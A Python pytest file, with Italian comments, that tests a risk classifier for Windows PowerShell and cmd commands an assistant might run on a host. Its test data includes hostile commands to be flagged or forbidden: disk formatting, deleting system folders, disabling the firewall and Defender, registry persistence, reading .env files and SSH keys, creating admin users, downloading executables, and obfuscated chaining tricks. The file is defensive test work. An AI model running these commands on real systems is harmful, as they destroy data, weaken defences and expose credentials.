"""Blocco 8.3 — valutazione del rischio dei comandi per il terminale host (Windows)."""
from __future__ import annotations

import pytest

from app.services import host_risk as hr
from app.services.host_risk import CMD, FORBIDDEN, GREEN, POWERSHELL, RED, YELLOW, assess

PS, C = POWERSHELL, CMD

# ------------------------------------------------------------------------------------------------ verde

GREEN_COMMANDS = [
    (PS, "Get-ChildItem C:\\Users\\me\\Documents"), (PS, "dir"), (PS, "ls -Force"), (PS, "gci -Recurse -Filter *.py"),
    (PS, "Get-Content app.log -Tail 50"), (PS, "cat notes.txt"), (PS, "type notes.txt"),
    (PS, "Select-String -Path *.log -Pattern 'error|warn'"), (PS, "Test-Path C:\\Temp"), (PS, "Get-Item C:\\Temp"),
    (PS, "Get-Process"), (PS, "Get-Service"), (PS, "Get-CimInstance Win32_OperatingSystem"), (PS, "systeminfo"),
    (PS, "whoami"), (PS, "whoami /all"), (PS, "hostname"), (PS, "Get-Location"), (PS, "pwd"),
    (PS, "ipconfig"), (PS, "ipconfig /all"), (PS, "Get-NetIPConfiguration"), (PS, "Get-NetAdapter"),
    (PS, "Test-NetConnection 8.8.8.8 -Port 443"), (PS, "ping -n 2 8.8.8.8"), (PS, "nslookup example.com"), (PS, "netstat -ano"),
    (PS, "git status"), (PS, "git log --oneline -n 5"), (PS, "git diff --stat"), (PS, "git branch"), (PS, "git branch -a -v"),
    (PS, "docker ps"), (PS, "docker ps -a"), (PS, "docker stats --no-stream"), (PS, "docker logs jarvis_backend --tail 50"),
    (PS, "wsl --status"), (PS, "wsl -l -v"), (PS, "wsl --list --verbose"),
    (PS, "Get-Process | Sort-Object WorkingSet -Descending"),
    (PS, "Get-Process | Sort-Object WorkingSet -Descending | Select-Object -First 5"),
    (PS, "Get-Process | Where-Object CPU -gt 10"), (PS, "Get-Content app.log | Select-String error"),
    (PS, "Get-Service | Format-Table -AutoSize"), (PS, "docker ps | Select-String jarvis"),
    (PS, "Get-ChildItem $env:USERPROFILE\\Documents"), (PS, "Get-Content .env.example"),
    (C, "dir C:\\"), (C, "type a.txt"), (C, "type a.txt | findstr error"), (C, "ipconfig /all"), (C, "whoami"),
    (C, "netstat -ano | findstr 8000"), (C, "docker ps"), (C, "git status"), (C, "ping -n 1 8.8.8.8"),
]


@pytest.mark.parametrize("language,code", GREEN_COMMANDS)
def test_read_only_commands_are_green(language, code):
    a = assess(language, code)
    assert a.level == GREEN, (code, a)
    assert a.kind is None and not a.saveable


# Ogni comando verde, con un «trucco» in coda, NON deve restare verde (guardia anti-trick).
TRICKS_PS = [
    " > out.txt", " >> out.txt", "; Start-Sleep 1", " && calc", " || calc", " & calc", " | Remove-Item", " | Stop-Process",
    " $(calc)", " `calc", " | ForEach-Object { calc }", "\ncalc", "\r\ncalc", " | Out-File x.txt", " | Set-Content x.txt",
    " | iex", " ; Remove-Item -Recurse x", " (calc)", " + 'x'", " $x",
]
TRICKS_CMD = [" > out.txt", " >> out.txt", " & calc", " && calc", " || calc", " ^& calc", " %COMSPEC%", " | calc", "\ncalc", " (calc)"]


@pytest.mark.parametrize("language,code", GREEN_COMMANDS)
def test_no_trick_keeps_a_green_command_green(language, code):
    for trick in (TRICKS_PS if language == PS else TRICKS_CMD):
        a = assess(language, code + trick)
        assert a.level != GREEN, (code + trick, a)


def test_operators_inside_quotes_do_not_chain_but_the_guard_stays_strict_for_dollars_and_backticks():
    assert assess(PS, "Select-String -Pattern 'a;b' x.log").level == GREEN          # `;` dentro apici: letterale
    assert assess(PS, 'Select-String -Pattern "a|b" x.log').level == GREEN
    assert assess(PS, 'Select-String -Pattern "$x" x.log').level == YELLOW             # espansione dentro virgolette doppie
    assert assess(PS, 'Select-String -Pattern "$env:USERNAME" x.log').level == GREEN
    assert assess(PS, "Select-String -Pattern '$(calc)' x.log").level == GREEN         # apici singoli: nessuna espansione


@pytest.mark.parametrize("language,code", [
    (PS, "git -c core.pager=calc log"), (PS, "git branch nuovo"), (PS, "git branch -D x"), (PS, "git diff --output=x.txt"),
    (PS, "git log --ext-diff"), (PS, "git commit -m x"), (PS, "docker logs -f x"), (PS, "docker logs --follow x"),
    (PS, "docker stats"), (PS, "docker run alpine"), (PS, "docker -H tcp://x ps"), (PS, "wsl -l -v foo"), (PS, "wsl ls"),
    (PS, "ipconfig /release"), (PS, "ipconfig /renew"), (PS, "ipconfig /flushdns"), (PS, "hostname nuovo"),
    (PS, "ping -t 8.8.8.8"), (PS, "nslookup"), (PS, "netstat 5"), (PS, "Get-Content x.log -Wait"),
    (PS, "C:\\evil\\ipconfig.exe"), (PS, ".\\ipconfig.exe"), (PS, "Sort-Object x"), (PS, "Set-Date 01/01/2020"),
    (PS, "Get-Process | ForEach-Object Name"), (PS, "Get-Process | Out-File p.txt"), (PS, "Get-Process | Remove-Item"),
    (C, "ipconfig /release"), (C, "del a.txt"), (C, "type a.txt | calc"),
])
def test_near_misses_are_not_green(language, code):
    assert assess(language, code).level != GREEN, code


# ------------------------------------------------------------------------------------------------ giallo

@pytest.mark.parametrize("language,code,kind", [
    (PS, "docker compose restart", "docker compose restart"), (PS, "docker compose restart backend", "docker compose restart"),
    (PS, "docker-compose restart backend", "docker compose restart"),
    (PS, "git add .", "git add"), (PS, "git add -A", "git add"), (PS, "git commit -m 'fix'", "git commit"),
    (PS, "mkdir build", "mkdir"), (PS, "md build", "mkdir"), (PS, "New-Item -ItemType Directory -Path build", "mkdir"),
    (PS, "Copy-Item a.txt b.txt", "copy-item"), (PS, "cp a b", "copy-item"), (C, "copy a.txt b.txt", "copy-item"),
    (PS, "npm run build", "npm run build"),
    (PS, "python tools\\check.py", "script:tools\\check.py"), (PS, "py check.py --verbose", "script:check.py"),
    (PS, ".\\deploy.ps1", "script:deploy.ps1"), (PS, "powershell -File .\\x.ps1", "script:x.ps1"),
    (C, "python check.py", "script:check.py"),
])
def test_recognised_reversible_families_are_yellow_and_saveable(language, code, kind):
    a = assess(language, code)
    assert (a.level, a.kind, a.saveable) == (YELLOW, kind, True), (code, a)
    assert hr.grant_key(a) == kind


def test_script_grants_are_per_script_not_per_interpreter():
    assert assess(PS, "python a.py").kind != assess(PS, "python b.py").kind
    assert assess(PS, ".\\A.ps1").kind == assess(PS, "./a.ps1").kind        # maiuscole e separatori non contano


@pytest.mark.parametrize("language,code", [
    (PS, "docker compose restart; docker compose restart"),      # più istruzioni
    (PS, "git commit -m x > log.txt"),                           # redirezione
    (PS, "git commit -m \"$(calc)\""),                           # sottoshell
    (PS, "mkdir x; calc"),
    (PS, "docker compose up -d"), (PS, "docker compose down"), (PS, "docker stop x"), (PS, "docker rm -f x"),
    (PS, "git push"), (PS, "git reset --hard"), (PS, "npm run build --foo"), (PS, "npm install"),
    (PS, "python -c 'print(1)'"), (PS, "powershell -Command Get-Date"), (PS, "cmd /c dir"),
    (PS, "Remove-Item a.txt"), (C, "del a.txt"), (PS, "Invoke-WebRequest https://example.com"),
    (PS, "Restart-Service foo"), (PS, "Set-Content a.txt hi"), (PS, "New-Item -ItemType File a.txt"),
    (PS, "somethingunknown --flag"), (C, "ipconfig /release"),
])
def test_everything_else_is_yellow_but_never_saveable(language, code):
    a = assess(language, code)
    assert a.level in (YELLOW, RED), (code, a)
    assert not a.saveable and hr.grant_key(a) is None


def test_a_script_path_with_a_directory_is_not_recognised_as_a_local_interpreter():
    assert not assess(PS, "C:\\evil\\python.exe a.py").saveable


# ------------------------------------------------------------------------------------------------ rosso

@pytest.mark.parametrize("language,code", [
    (PS, "Remove-Item -Recurse -Force C:\\tmp\\x"), (PS, "Remove-Item C:\\tmp\\x -Recurse"), (PS, "rm -r x"), (PS, "ri -Rec x"),
    (PS, "Get-ChildItem x -Recurse | Remove-Item"), (PS, "gci | rm"),
    (C, "del /s /q C:\\tmp\\x"), (C, "rd /s /q C:\\tmp\\x"), (C, "rmdir /s x"), (C, "erase /s x"),
    (PS, "taskkill /F /IM notepad.exe"), (C, "taskkill /im notepad.exe"), (PS, "Stop-Process -Name notepad"),
    (PS, "Get-Process notepad | Stop-Process"), (PS, "kill 1234"),
    (PS, "Stop-Service Spooler"), (PS, "sc stop Spooler"), (C, "net stop Spooler"),
    (PS, "Stop-Computer"), (PS, "Restart-Computer -Force"), (C, "shutdown /s /t 0"), (C, "shutdown /r"),
    (PS, "iex 'calc'"), (PS, "Invoke-Expression $x"), (PS, "powershell -EncodedCommand AAAA"), (PS, "powershell -enc AAAA"),
    (PS, "Start-Process calc -Verb RunAs"),
    (PS, "wsl --shutdown"), (PS, "wsl -t Ubuntu"), (PS, "wsl --terminate Ubuntu"),
    (PS, "Rem`ove-It`em -Recurse x"), (PS, "Remove-Item -Recurse x; Get-Date"), (PS, "Get-Date; taskkill /F /IM x.exe"),
    (C, "cmd /c del /s x"), (PS, "cmd /c \"taskkill /F /IM x.exe\""),
])
def test_destructive_or_disruptive_commands_need_a_single_confirmation_never_saveable(language, code):
    a = assess(language, code)
    assert a.level == RED, (code, a)
    assert not a.saveable and a.kind is None and hr.grant_key(a) is None


def test_red_outranks_a_recognised_family_in_the_same_command():
    a = assess(PS, "docker compose restart; Remove-Item -Recurse x")
    assert a.level == RED and a.kind is None


# ---------------------------------------------------------------------------------------------- vietato

@pytest.mark.parametrize("language,code", [
    (PS, "Format-Volume -DriveLetter D"), (PS, "format D: /fs:ntfs"), (C, "format d: /q"), (C, "diskpart"), (PS, "Clear-Disk -Number 1 -RemoveData"),
    (PS, "Remove-Partition -DriveLetter D"), (PS, "Initialize-Disk 1"), (C, "cipher /w:C:\\"),
    (PS, "Remove-Item -Recurse -Force C:\\Windows"), (PS, "Remove-Item C:\\Windows\\System32 -Recurse"), (PS, "rm -r C:\\Windows\\Temp"),
    (C, "rd /s /q C:\\Windows"), (C, "rd /s /q C:\\Program Files"), (C, "rd /s /q \"C:\\Program Files (x86)\\App\""),
    (PS, "Remove-Item C:\\Windows\\notepad.exe"), (PS, "Remove-Item 'C:\\Program Files\\App' -Recurse"),
    (PS, "Remove-Item -Recurse C:\\"), (PS, "Remove-Item -Recurse D:\\"), (C, "rd /s /q c:/windows"),
    (PS, "Remove-Item -Recurse -Force $env:SystemRoot"), (PS, "Remove-Item -Recurse $env:windir\\Temp"), (C, "rd /s /q %SystemRoot%"),
    (PS, "Remove-Item -Recurse C:\\Users"), (PS, "Remove-Item -Recurse C:\\Users\\mario"), (PS, "Remove-Item -Recurse C:\\ProgramData"),
    (PS, "Set-NetFirewallProfile -Profile Domain,Public,Private -Enabled False"), (PS, "Set-NetFirewallProfile -Enabled 0"),
    (C, "netsh advfirewall set allprofiles state off"), (C, "netsh firewall set opmode disable"),
    (PS, "Set-ItemProperty -Path HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -Name x -Value calc.exe"),
    (PS, "New-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce' -Name x -Value y"),
    (C, "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d calc.exe"),
    (PS, "Set-MpPreference -DisableRealtimeMonitoring $true"),
    (PS, "Get-Content secrets\\host_bridge\\id_ed25519"), (PS, "cat ./secrets/host_bridge/known_hosts"), (C, "type secrets\\host_bridge\\id_ed25519"),
    (PS, "Get-Content C:\\ssh\\id_ed25519"), (PS, "Copy-Item secrets\\host_bridge x"), (PS, "Get-Content .env"), (PS, "Get-Content .\\.env"),
    (PS, "cat backend/.env"), (PS, "Get-Content .env.production"), (PS, "git add .env"), (PS, "Select-String x .env"),
    (PS, "Get-Content 'C:\\app\\.env'"), (PS, "Get-Content \"C:\\app\\.env\""),
    (PS, "Get-Content C:\\ProgramData\\ssh\\administrators_authorized_keys"), (PS, "Add-Content C:\\ProgramData\\ssh\\sshd_config 'x'"),
    (PS, "Get-Content ~/.ssh/authorized_keys"), (PS, "Set-Content administrators_authorized_keys x"),
    (PS, "wsl --unregister Ubuntu"), (C, "cmd /c rd /s /q C:\\Windows"), (PS, "powershell -Command \"Remove-Item -Recurse C:\\Windows\""),
    (PS, "Re`move-Item -Recurse C:\\Win`dows"),
])
def test_forbidden_commands_never_run_and_cannot_be_approved(language, code):
    a = assess(language, code)
    assert a.level == FORBIDDEN, (code, a)
    assert not a.saveable and a.kind is None


@pytest.mark.parametrize("language,code", [
    (PS, "Get-Content .env.example"), (PS, "Get-Content .env.sample"), (PS, "Get-Content .environment"), (PS, "Get-Content my.environment.txt"),
    (PS, "Remove-Item -Recurse C:\\Users\\mario\\tmp"), (PS, "Remove-Item -Recurse C:\\ProgramData\\MyApp"),
    (PS, "Remove-Item -Recurse D:\\build"), (PS, "Get-ChildItem C:\\Windows"), (PS, "Get-Content C:\\Windows\\win.ini"),
    (PS, "git add backend/app/services/host_bridge.py"), (PS, "Get-Content docs/HOST_BRIDGE.md"), (PS, "Format-Table"),
])
def test_forbidden_patterns_do_not_catch_innocent_lookalikes(language, code):
    assert assess(language, code).level != FORBIDDEN, code


def test_forbidden_beats_everything_even_with_a_green_prefix():
    assert assess(PS, "Get-Process; Format-Volume -DriveLetter D").level == FORBIDDEN
    assert assess(PS, "git status | Select-String x; Get-Content .env").level == FORBIDDEN


# ------------------------------------------------------------------------------------------- robustezza

@pytest.mark.parametrize("language,code", [
    (PS, ""), (PS, "   "), (PS, "\n"), (PS, ";"), (PS, "|"), (PS, "&"), (PS, "'"), (PS, '"'), (PS, "Get-Process 'x"), (C, 'dir "x'),
    ("bash", "ls"), (PS, "x" * 30_000), (PS, "\x00"), (PS, "Get-Process\x00Stop-Process"), (PS, "`"), (C, "^"),
])
def test_odd_input_never_raises_and_is_never_green(language, code):
    a = assess(language, code)
    assert a.level != GREEN and not a.saveable


def test_assessment_serialises_for_the_audit_and_the_ui():
    d = assess(PS, "git commit -m x").to_dict()
    assert d == {
        "level": "yellow", "kind": "git commit", "saveable": True,
        "reasons": [{"tag": "modifies", "message": "Modifica reversibile: git commit."}],
    }
    assert assess(PS, "whoami").to_dict()["saveable"] is False


def test_assessment_is_deterministic_and_has_no_hidden_state():
    codes = ["whoami", "Remove-Item -Recurse x", "git add .", "Get-Content .env"]
    assert [assess(PS, c) for c in codes] == [assess(PS, c) for c in codes]


def test_chained_read_only_commands_are_not_green():
    for language, code in [(PS, "Get-Process; Get-Service"), (PS, "git status && git log"), (PS, "dir & dir"), (PS, "whoami || hostname"),
                           (C, "dir & dir"), (PS, "whoami\nhostname")]:
        a = assess(language, code)
        assert a.level == YELLOW and "chained" in a.tags and not a.saveable, (code, a)


def test_dangerous_words_inside_a_read_only_filter_do_not_raise_the_level():
    assert assess(PS, "Get-Content a.log | Select-String shutdown").level == GREEN
    assert assess(PS, "docker logs x | Select-String taskkill").level == GREEN
    assert assess(PS, "Get-Content a.log | Select-String 'Remove-Item -Recurse'").level == GREEN


def test_a_family_name_with_a_path_is_not_recognised():
    for code in ("C:\\evil\\cp.exe a b", ".\\mkdir x", "C:\\x\\copy.exe a b", "C:\\x\\git.exe add ."):
        assert not assess(PS, code).saveable, code


def test_an_escaped_quote_does_not_hide_the_rest_of_the_command():
    a = assess(PS, "Get-Date `\' ; Remove-Item -Recurse x")
    assert a.level == RED


PURE_BLOCKS = [
    "Get-Process | Sort-Object WorkingSet -Descending | Select-Object -First 5 | Format-Table Name, Id, @{Name='RAM (MB)';Expression={[math]::Round($_.WorkingSet / 1MB, 2)}}, CPU -AutoSize",
    "Get-Process | Select-Object Name, @{N='MB';E={[math]::Round($_.WorkingSet/1MB)}}",
    "Get-Process | Select-Object @{Expression={$_.Id * 2};Name='x'}",
    "Get-Process | Where-Object { $_.CPU -gt 10 }", "Get-Process | Where-Object { $_.Name -like 'chrome*' }",
    "Get-Process | Sort-Object { $_.WorkingSet } -Descending", "Get-Service | Where-Object { $_.Status -eq 'Running' }",
    "Get-Process | Where-Object { $_.WorkingSet / 1MB -gt 100 }",
]


@pytest.mark.parametrize("code", PURE_BLOCKS)
def test_pure_calculated_properties_and_simple_filters_stay_green(code):
    assert assess(PS, code).level == GREEN, code


@pytest.mark.parametrize("code", [
    "Get-Process | Where-Object { calc }", "Get-Process | Select-Object @{N='x';E={ Remove-Item -Recurse a }}",
    "Get-Process | Where-Object { $_.CPU -gt (calc) }", "Get-Process | Where-Object { $_.CPU -gt 1; calc }",
    "Get-Process | Select-Object @{Name='x';Expression={$_.Id}} ; calc", "Get-Process | Select @{n='x';e={$(calc)}}",
    "Get-Process | Where-Object { $_.Name -like \"$x\" }", "Get-Process | Where-Object { $_.Kill() }",
    "Get-Process | Where-Object { $_.CPU -gt 1 } > x.txt", "Get-Process | ForEach-Object { $_.Kill() }",
    "Get-Process | Select-Object @{N='x';E={[math]::Round($_.WorkingSet.Foo())}}", "Get-Process | Where-Object { [IO.File]::Delete('x') }",
    "Get-Process | Select-Object @{N='x';E={Get-Date}}", "Get-Process | Sort-Object { Remove-Item x }",
    "Get-Process | Select-Object @{N='x';E={$_.Id}}; Stop-Process -Name a",
])
def test_blocks_with_anything_beyond_pure_arithmetic_are_not_green(code):
    assert assess(PS, code).level != GREEN, code


def test_a_semicolon_inside_a_block_is_not_reported_as_a_second_command():
    a = assess(PS, "Get-Process | Where-Object { $_.CPU -gt 1; calc }")
    assert "chained" not in a.tags and "unknown_command" not in a.tags and a.tags == ("dynamic_syntax",)


@pytest.mark.parametrize("code", [
    "Get-Process | Select-Object @{N='x';E={'abc'}}",                         # una stringa non è un'espressione numerica
    "Get-Process | Select-Object @{N='x';E={[math]::Round($_.Id, $_.Id)}}",  # secondo argomento solo numerico
    "Get-Process | Select-Object @{N='x';E={[math]::Foo($_.Id)}}",             # solo Round/Floor/Ceiling/Abs
    "Get-Process | Sort-Object { $_.Id -gt 1 }",                               # il confronto è ammesso solo in Where-Object
    "Get-Process | Where-Object { $_.Name -like 'a$b' }",                      # niente `$` dentro le stringhe
])
def test_the_pure_block_grammar_is_strict(code):
    assert assess(PS, code).level != GREEN, code


def test_kind_survives_harmless_output_filter():
    a = assess("powershell", "New-Item -ItemType Directory -Path 'C:\\temp\\x' -Force | Select-Object FullName, Exists")
    assert a.level == "yellow" and a.kind == "mkdir" and a.saveable


def test_kind_lost_when_later_stage_is_not_a_filter():
    for code in ("mkdir x | foo", "mkdir x | Remove-Item", "git commit -m a | Out-File x.txt"):
        a = assess("powershell", code)
        assert a.kind is None and not a.saveable, code


def test_kind_survives_out_null():
    a = assess("powershell", "New-Item -ItemType Directory -Path 'C:\\temp\\x' -Force | Out-Null")
    assert a.level == "yellow" and a.kind == "mkdir" and a.saveable
    assert assess("powershell", "mkdir x | Out-File y.txt").kind is None


_PROSA = (
    "Il sistema è del tutto nuovo: usa kill, rd e rm come parole; cartella C:\\Users\\Giovanni e C:\\Windows ricordate.\n"
    "Versione: bozza, con a: b: c:\\ e Program Files nel testo."
)


def test_here_string_prose_written_to_a_file_is_not_a_forbidden_command():
    code = f"$p = 'C:\\Users\\Giovanni\\Desktop\\x\\t.md'\n@'\n{_PROSA}\n'@ | Set-Content -LiteralPath $p -Encoding utf8\nGet-Item -LiteralPath $p | Select-Object FullName, Length | ConvertTo-Json -Compress"
    a = assess("powershell", code)
    assert a.level == "yellow", a.to_dict()
    dq = code.replace("@'", '@"').replace("'@", '"@')
    assert assess("powershell", dq).level == "yellow"


@pytest.mark.parametrize("code", [
    "Remove-Item -Recurse C:\\Windows",
    "@'\nx\n'@ | Remove-Item -Recurse",
    "Remove-Item @'\nC:\\Windows\n'@",
    "iex @'\nRemove-Item C:\\Windows -Recurse\n'@",
    "& ([scriptblock]::Create(@'\nrd /s C:\\Windows\n'@))",
    "powershell -c @'\nrd /s C:\\Windows\n'@",
])
def test_here_string_does_not_hide_dangerous_commands(code):
    assert assess("powershell", code).level in ("forbidden", "red", "yellow")
    assert assess("powershell", code).level != "green"
    if "Windows" in code and ("Remove-Item" in code or "rd /s" in code):
        assert assess("powershell", code).level in ("forbidden", "red")


# ------------------------------------------------------------------------------------------------ 10.5: verdi e rossi nuovi
# Politica scelta dall'utente dopo la misura su 104 comandi etichettati (app/tools/eval_data/host_commands.jsonl).

NEW_GREEN = [
    (PS, "Get-Date"), (PS, "Get-Date -Format yyyy-MM-dd"), (PS, "Get-Command python"), (PS, "gcm git"), (PS, "Get-FileHash .\\a.zip"),
    (PS, "Get-ComputerInfo"), (PS, "Get-NetTCPConnection -LocalPort 8000"), (PS, "tasklist"), (PS, "tasklist /v"), (PS, "tasklist /svc"),
    (C, "ver"), (C, "tasklist"),
    (PS, "python --version"), (PS, "python -V"), (PS, "py --version"), (PS, "node -v"), (PS, "node --version"), (PS, "npm -v"),
    (PS, "npm --version"), (PS, "git --version"), (PS, "docker --version"), (PS, "docker -v"), (PS, "pip --version"),
    (PS, "pip list"), (PS, "pip list --outdated"), (PS, "pip freeze"), (PS, "pip3 list --format=json"),
    (PS, "docker compose ps"), (PS, "docker compose logs backend"), (PS, "docker compose logs --tail 50 backend"),
    (PS, "docker images"), (PS, "docker images -a"),
    (PS, "Get-Date | Select-Object Year"),
]


@pytest.mark.parametrize("language,code", NEW_GREEN)
def test_new_green(language, code):
    assert assess(language, code).level == GREEN, code


NEW_NOT_GREEN = [
    (PS, "python -v"), (PS, "python -c 'print(1)'"), (PS, "python script.py"), (PS, "python"), (PS, "python --version; calc"),
    (PS, "node"), (PS, "node app.js"), (PS, "node -e 1"), (PS, "npm install"), (PS, "npm -v x"), (PS, "npm test"),
    (PS, "pip install requests"), (PS, "pip uninstall x"), (PS, "pip list --user"), (PS, "pip download x"),
    (PS, "tasklist /s otropc /u admin /p pw"), (PS, "tasklist /fi \"imagename eq a\""),
    (PS, "docker compose up -d"), (PS, "docker compose logs -f"), (PS, "docker compose logs --follow backend"),
    (PS, "docker compose logs -tf backend"), (PS, "docker compose exec backend sh"), (PS, "docker compose"),
    (PS, "docker images --filter x"), (PS, "docker version"), (PS, "git --version; calc"), (PS, "git --version x"),
    (PS, "ver | calc"), (C, "ver x"), (PS, "C:\\evil\\python.exe --version"), (PS, "Get-Date | Out-File d.txt"),
    (PS, "Get-Command python | Remove-Item"),
]


@pytest.mark.parametrize("language,code", NEW_NOT_GREEN)
def test_new_near_misses_are_not_green(language, code):
    assert assess(language, code).level != GREEN, code


NEW_RED = [
    (PS, "git reset --hard HEAD~1", "git_destructive"), (PS, "git reset --hard", "git_destructive"),
    (PS, "git clean -fdx", "git_destructive"), (PS, "git clean -f", "git_destructive"), (PS, "git clean --force -d", "git_destructive"),
    (PS, "git push --force origin main", "git_destructive"), (PS, "git push -f", "git_destructive"),
    (PS, "git push origin main --force-with-lease", "git_destructive"),
    (PS, "docker system prune -a --volumes", "docker_destructive"), (PS, "docker volume prune", "docker_destructive"),
    (PS, "docker image prune", "docker_destructive"), (PS, "docker rm -f backend", "docker_destructive"),
    (PS, "docker rmi --force x", "docker_destructive"), (PS, "docker volume rm qdrant_data", "docker_destructive"),
    (PS, "docker compose down -v", "docker_destructive"), (PS, "docker compose down --volumes", "docker_destructive"),
    (PS, "docker-compose down -v", "docker_destructive"),
    (PS, "Set-ExecutionPolicy Unrestricted", "security_change"), (PS, "reg add HKLM\\Software\\X /v a /d 1", "security_change"),
    (PS, "reg delete HKLM\\Software\\X /f", "security_change"), (PS, "reg add HKEY_LOCAL_MACHINE\\Software\\X", "security_change"),
    (PS, "Set-ItemProperty HKLM:\\Software\\X -Name a -Value 1", "security_change"),
    (PS, "net user prova Password1 /add", "security_change"), (PS, "net localgroup administrators prova /add", "security_change"),
    (PS, "New-LocalUser prova", "security_change"), (PS, "Add-LocalGroupMember -Group Administrators -Member x", "security_change"),
    (PS, "schtasks /create /tn Prova /tr notepad.exe /sc daily", "security_change"), (PS, "schtasks /delete /tn Prova /f", "security_change"),
    (PS, "sc delete MioServizio", "security_change"), (PS, "sc create X binPath= c:\\a.exe", "security_change"),
    (PS, "New-Service -Name X -BinaryPathName c:\\a.exe", "security_change"),
    (PS, "netsh advfirewall firewall add rule name=X dir=in action=allow protocol=TCP localport=80", "security_change"),
    (PS, "netsh interface ip set address Ethernet static 1.2.3.4", "security_change"),
    (PS, "Invoke-WebRequest http://x.example/a.exe -OutFile a.exe", "download_executable"),
    (PS, "iwr http://x.example/a.ps1 -o a.ps1", "download_executable"), (PS, "curl -o setup.msi http://x.example/setup.msi", "download_executable"),
    (PS, "wget http://x.example/a.bat", "download_executable"), (PS, "certutil -urlcache -f http://x.example/a.exe a.exe", "download_executable"),
    (C, "curl -o a.exe http://x.example/a.exe", "download_executable"),
    # offuscamenti semplici: virgolette e backtick vengono tolti come fa la shell
    (PS, "g\"it\" reset --hard", "git_destructive"), (PS, "git re`set --hard", "git_destructive"),
    (PS, "Set-Execution`Policy Bypass", "security_change"),
]


@pytest.mark.parametrize("language,code,tag", NEW_RED)
def test_new_red(language, code, tag):
    a = assess(language, code)
    assert a.level == RED and tag in a.tags and not a.saveable, (code, a)


NEW_STAYS_YELLOW = [
    (PS, "git push origin main"), (PS, "git push -u origin feature-fix"), (PS, "git push --follow-tags"), (PS, "git push origin feature-fix"),
    (PS, "git clean -n"), (PS, "git clean --dry-run"), (PS, "git reset HEAD file.txt"), (PS, "git reset --soft HEAD~1"),
    (PS, "git pull"), (PS, "git checkout -b x"), (PS, "git stash"),
    (PS, "docker compose down"), (PS, "docker compose down --remove-orphans"), (PS, "docker rm backend"), (PS, "docker rmi x"),
    (PS, "docker compose up -d"), (PS, "docker volume ls"), (PS, "docker volume inspect x"),
    (PS, "Invoke-WebRequest https://example.com"), (PS, "curl https://example.com"), (PS, "curl -o pagina.html https://example.com"),
    (PS, "Invoke-WebRequest https://example.com/dati.json -OutFile dati.json"), (PS, "wget https://example.com/immagine.png"),
    (PS, "reg add HKCU\\Software\\X /v a /d 1"), (PS, "reg query HKLM\\Software\\Microsoft"), (PS, "net user"),
    (PS, "net user prova"), (PS, "schtasks /query"), (PS, "sc query"), (PS, "netsh interface show interface"),
    (PS, "Get-ExecutionPolicy"),
]


@pytest.mark.parametrize("language,code", NEW_STAYS_YELLOW)
def test_new_rules_do_not_overreach(language, code):
    assert assess(language, code).level == YELLOW, (code, assess(language, code))


def test_new_green_inside_wrapper_is_not_green():
    for code in ('powershell -Command "python --version"', 'cmd /c "tasklist"', "Start-Process python --version"):
        assert assess(PS, code).level != GREEN, code


def test_red_still_wins_over_new_green():
    assert assess(PS, "python --version; git reset --hard").level == RED
    assert assess(PS, "tasklist | Stop-Process").level == RED
